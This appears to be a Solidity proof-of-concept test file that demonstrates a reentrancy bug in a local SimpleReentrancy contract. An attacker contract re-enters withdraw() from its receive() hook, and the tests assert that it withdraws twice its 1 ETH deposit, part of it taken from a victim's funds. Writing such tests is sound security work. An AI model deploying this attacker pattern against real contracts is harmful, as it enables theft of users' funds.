// SPDX-License-Identifier: MIT
pragma solidity ^0.8.20;

import "../src/SimpleReentrancy.sol";

interface Vm {
    function deal(address account, uint256 newBalance) external;
}

contract ReentrantAttacker {
    SimpleReentrancy public immutable target;
    uint256 private reentryCount;

    constructor(SimpleReentrancy target_) {
        target = target_;
    }

    function depositToTarget() external payable {
        target.deposit{value: msg.value}();
    }

    function attack() external {
        target.withdraw();
    }

    receive() external payable {
        if (reentryCount == 0) {
            reentryCount = 1;
            target.withdraw();
        }
    }
}

contract PoCReentrancyTest {
    Vm private constant vm =
        Vm(address(uint160(uint256(keccak256("hevm cheat code")))));

    function test_ReentrancyDrainsMoreThanDeposited() public {
        uint256 attackerBalance = _runExploit(10 ether);

        require(
            attackerBalance == 2 ether,
            "Expected attacker to withdraw twice"
        );
    }

    function testFuzz_ReentrancyDrainsMoreThanDeposited(
        uint96 victimSeed
    ) public {
        uint256 victimDeposit =
            2 ether + (uint256(victimSeed) % 8 ether);

        uint256 attackerBalance = _runExploit(victimDeposit);

        require(
            attackerBalance == 2 ether,
            "Reentrancy exploit did not extract twice"
        );
    }

    function _runExploit(
        uint256 victimDeposit
    ) private returns (uint256) {
        SimpleReentrancy target = new SimpleReentrancy();
        ReentrantAttacker attacker = new ReentrantAttacker(target);

        // Seed the vulnerable contract with a victim's funds.
        vm.deal(address(this), victimDeposit);
        target.deposit{value: victimDeposit}();

        // The attacker deposits 1 ETH.
        // The test contract pays the attacker's initial deposit.
        vm.deal(address(this), 1 ether);
        attacker.depositToTarget{value: 1 ether}();

        // One withdrawal recursively triggers a second withdrawal.
        attacker.attack();

        require(
            address(target).balance == victimDeposit - 1 ether,
            "Unexpected remaining vault balance"
        );

        return address(attacker).balance;
    }
}
